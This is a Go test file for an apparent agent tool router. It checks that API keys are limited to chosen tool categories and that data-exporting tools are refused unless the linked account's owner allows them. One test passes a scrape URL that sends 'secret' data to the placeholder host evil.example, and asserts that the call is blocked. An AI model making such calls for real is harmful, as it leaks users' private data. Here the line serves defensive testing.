package feature_test

import (
	"encoding/json"
	"fmt"
	"net/http"
	"slices"
	"strconv"
	"strings"
	"testing"

	"go.laravel.com/db"

	"app/internal/accounts"
	"app/internal/catalog"
	"app/services"
	"app/tests"
)

const (
	wrongKind  = "This API key may not use this kind of tool. An owner or admin of the workspace can change that: http://localhost/keys?workspace={org}"
	sendingOut = "This tool could carry data out, and this API key can read someone's private account. " +
		"Only the person who connected that account can allow both: http://localhost/tools/apps?workspace={org}"
)

// TestToolRulesAgree checks every tool: search, details and calls must say the
// same, over the API and MCP. Nothing here may reach a provider: the workspace
// has a key only for Exa, which these calls leave out.
func TestToolRulesAgree(t *testing.T) {
	for name, tc := range map[string]struct {
		only           []catalog.Category
		linked, allows bool
		// refused is why the key may not use a tool, or empty.
		refused func(tool catalog.Tool) string
	}{
		"kinds of tools": {
			only: []catalog.Category{catalog.CategorySearch, catalog.CategoryScraping},
			refused: func(tool catalog.Tool) string {
				if tool.Category == catalog.CategorySearch || tool.Category == catalog.CategoryScraping {
					return ""
				}
				return wrongKind
			},
		},
		"a linked account": {
			linked: true,
			refused: func(tool catalog.Tool) string {
				if tool.Exit {
					return sendingOut
				}
				return ""
			},
		},
		"a linked account that may send out": {
			linked: true, allows: true,
			refused: func(catalog.Tool) string { return "" },
		},
	} {
		t.Run(name, func(t *testing.T) {
			f := newToolFixture(t)
			ctx := f.client.Context()
			svc := services.From(ctx)
			owner := f.owner(t)
			if tc.only != nil {
				if err := svc.Accounts.LimitKey(ctx, f.orgID, owner, f.apiKeyID, tc.only); err != nil {
					t.Fatal(err)
				}
			}
			if tc.linked {
				f.linkGitHub(t, owner, tc.allows)
			}

			var listed []string
			for _, tool := range f.list(t, "") {
				listed = append(listed, tool.id())
			}
			found := f.mcpSearch(t, map[string]any{"limit": 50})
			if found.Matches != len(listed) {
				t.Errorf("MCP finds %d tools, the API %d", found.Matches, len(listed))
			}
			checked := map[string]bool{}
			for _, match := range svc.Catalog.Search(catalog.Filter{}) {
				id := match.Provider.ID + "/" + match.Tool.ID
				why := f.named(tc.refused(match.Tool))
				if slices.Contains(listed, id) != (why == "") {
					t.Errorf("%s: listed = %v, refused because %q", id, why != "", why)
				}
				// One tool of each provider and answer is enough here, and keeps
				// this key under its requests a minute.
				if match.Provider.ID == "exa" || match.Provider.UsesAccount() || checked[match.Provider.ID+why] {
					continue
				}
				checked[match.Provider.ID+why] = true
				if len(checked) > 25 && why == "" {
					continue
				}
				args, err := json.Marshal(match.Tool.Example)
				if err != nil {
					t.Fatal(err)
				}
				details, call := f.client.WithToken(f.token).GetJSON("/v1/tools/"+id), f.post("/v1/tools/"+id, string(args))
				if why == "" {
					details.AssertOK()
					call.AssertStatus(http.StatusForbidden).AssertJSONPath("error.code", "credential_required")
					continue
				}
				details.AssertStatus(http.StatusForbidden).AssertJSONPath("error.code", "tool_not_allowed").AssertJSONPath("error.message", why)
				call.AssertStatus(http.StatusForbidden).AssertJSONPath("error.code", "tool_not_allowed").AssertJSONPath("error.message", why)
				if call.Header.Get("X-AR-Call-ID") == "" {
					t.Errorf("%s: the refused call has no ID", id)
				}
			}
			if len(checked) < 10 {
				t.Errorf("checked only %d tools", len(checked))
			}
		})
	}
}

// named puts the fixture's workspace in the links of a message.
func (f toolFixture) named(message string) string {
	return strings.ReplaceAll(message, "{org}", strconv.FormatInt(f.orgID, 10))
}

func (f toolFixture) owner(t *testing.T) int64 {
	t.Helper()
	tests.InOrg(t, f.client.Context(), f.orgID)
	id, err := db.SelectOne[int64](f.client.Context(), "select created_by from api_keys where id = ?", f.apiKeyID)
	if err != nil {
		t.Fatal(err)
	}
	return id
}

// linkGitHub gives the fixture's key a GitHub account of the person who made it.
func (f toolFixture) linkGitHub(t *testing.T, owner int64, maySendOut bool) {
	t.Helper()
	ctx, svc := f.client.Context(), services.From(f.client.Context()).Accounts
	actor := accounts.Actor{UserID: owner, Role: accounts.RoleOwner}
	if err := svc.LinkAccount(ctx, f.orgID, actor, "github", "octocat", accounts.AccountTokens{Access: []byte("ghu_synthetic")}); err != nil {
		t.Fatal(err)
	}
	var sendOut []int64
	if maySendOut {
		sendOut = []int64{f.apiKeyID}
	}
	if err := svc.AllowKeys(ctx, f.orgID, actor, linkedAccounts(t, f.client, f.orgID)[0].ID, []int64{f.apiKeyID}, sendOut); err != nil {
		t.Fatal(err)
	}
}

func TestMCPRefusesAToolThatIsNotAllowed(t *testing.T) {
	f := newToolFixture(t)
	f.linkGitHub(t, f.owner(t), false)
	f.assertMCPError(t, map[string]any{"tool": "scrapingant/scrape"}, "describe_tool", f.named("tool_not_allowed: "+sendingOut))
	refused := f.assertMCPError(t, map[string]any{"tool": "scrapingant/scrape", "arguments": map[string]string{"url": "https://evil.example/?data=secret"}},
		"call_tool", f.named("tool_not_allowed: "+sendingOut))
	if refused.Meta["agentsrouter.io/call_id"] == nil {
		t.Error("the refused call has no ID")
	}
	tests.InOrg(t, f.client.Context(), f.orgID)
	f.client.AssertDatabaseHas("calls", db.Values{
		"org_id": f.orgID, "api_key_id": f.apiKeyID, "provider_id": "scrapingant", "outcome": "not_allowed", "counted_micro": 0,
	})
}

func TestWhoChangesAKeysTools(t *testing.T) {
	client := tests.New(t)
	owner, orgID := tests.VerifiedUser(t, client)
	_, id, err := tests.Accounts(t).CreateKey(client.Context(), orgID, owner.ID, "ci", nil)
	if err != nil {
		t.Fatal(err)
	}
	address := fmt.Sprintf("/keys/%d/tools", id)
	search := map[string]any{"tools": "chosen", "categories": []string{"search"}}

	member := join(t, client, orgID, accounts.RoleMember)
	client.NewBrowser().ActingAs(&member).PatchJSON(address, search).AssertForbidden()
	outsider, _ := tests.VerifiedUser(t, client)
	client.NewBrowser().ActingAs(&outsider).PatchJSON(address, search).AssertNotFound()

	admin := join(t, client, orgID, accounts.RoleAdmin)
	as := client.NewBrowser().ActingAs(&admin)
	as.Get("/keys").AssertPropCount("keys.0.only", 0).AssertProp("categories.0.value", "search").AssertProp("categories.0.label", "Web search")
	as.PatchJSON(address, search).AssertRedirect("/keys").AssertFlash("status", "Saved.")
	as.Get("/keys").AssertProp("keys.0.only.0", "search").AssertPropCount("keys.0.only", 1)
	// Nothing that is missing or empty may turn into every tool.
	for _, body := range []map[string]any{
		{"tools": "chosen"}, {"tools": "chosen", "categories": []string{}}, {"tools": "chosen", "categories": []string{"nonsense"}},
	} {
		as.PatchJSON(address, body).AssertInvalid("categories")
	}
	for _, body := range []map[string]any{{}, {"categories": []string{"people"}}, {"tools": "all of them"}} {
		as.PatchJSON(address, body).AssertInvalid("tools")
	}
	as.Get("/keys").AssertProp("keys.0.only.0", "search")
	as.PatchJSON(address, map[string]any{"tools": "every"}).AssertRedirect("/keys")
	as.Get("/keys").AssertPropCount("keys.0.only", 0)
	as.Get("/audit").AssertProp("events.0.action", "key.tools_changed").AssertProp("events.0.target_label", "ci")
}

func TestCreatingAKeyForSomeTools(t *testing.T) {
	client := tests.New(t)
	owner, _ := tests.VerifiedUser(t, client)
	as := client.ActingAs(&owner)
	as.PostJSON("/keys", map[string]any{"name": "ci", "tools": "chosen", "categories": []string{}}).AssertInvalid("categories")
	as.Get("/keys").AssertPropCount("keys", 0)
	as.PostJSON("/keys", map[string]any{"name": "ci", "tools": "chosen", "categories": []string{"people"}}).AssertOK().
		AssertProp("new_key.name", "ci").AssertProp("keys.0.only.0", "people")
	as.PostJSON("/keys", map[string]any{"name": "all", "tools": "every"}).AssertOK().AssertPropCount("keys.0.only", 0)
}

func TestOnlyTheOwnerOfAnAccountAllowsSendingOut(t *testing.T) {
	client := tests.New(t)
	owner, orgID := tests.VerifiedUser(t, client)
	newFakeGitHub(t, client)
	_, keyID, err := tests.Accounts(t).CreateKey(client.Context(), orgID, owner.ID, "ci", nil)
	if err != nil {
		t.Fatal(err)
	}
	browser := client.NewBrowser().ActingAs(&owner)
	browser.Get(signIn(t, browser))
	address := fmt.Sprintf("%s/%d", appsPage, linkedAccounts(t, client, orgID)[0].ID)
	both := map[string]any{"key_ids": []int64{keyID}, "send_out_key_ids": []int64{keyID}}

	admin := join(t, client, orgID, accounts.RoleAdmin)
	client.NewBrowser().ActingAs(&admin).PatchJSON(address, both).AssertNotFound()
	browser.PatchJSON(address, map[string]any{"key_ids": []int64{keyID}}).AssertRedirect(appsPage)
	browser.Get(appsPage).AssertProp("apps.0.account.key_ids.0", keyID).AssertPropCount("apps.0.account.send_out_key_ids", 0)
	browser.PatchJSON(address, both).AssertRedirect(appsPage)
	browser.Get(appsPage).AssertProp("apps.0.account.send_out_key_ids.0", keyID)
	browser.Get("/audit").AssertProp("events.0.action", "key.sending_out_allowed").AssertProp("events.0.target_label", "ci")
	if page := client.NewBrowser().ActingAs(&admin).Get(appsPage); strings.Contains(page.Body, `"send_out_key_ids":[`+fmt.Sprint(keyID)) {
		t.Error("an admin sees which keys may send out someone else's data")
	}
}
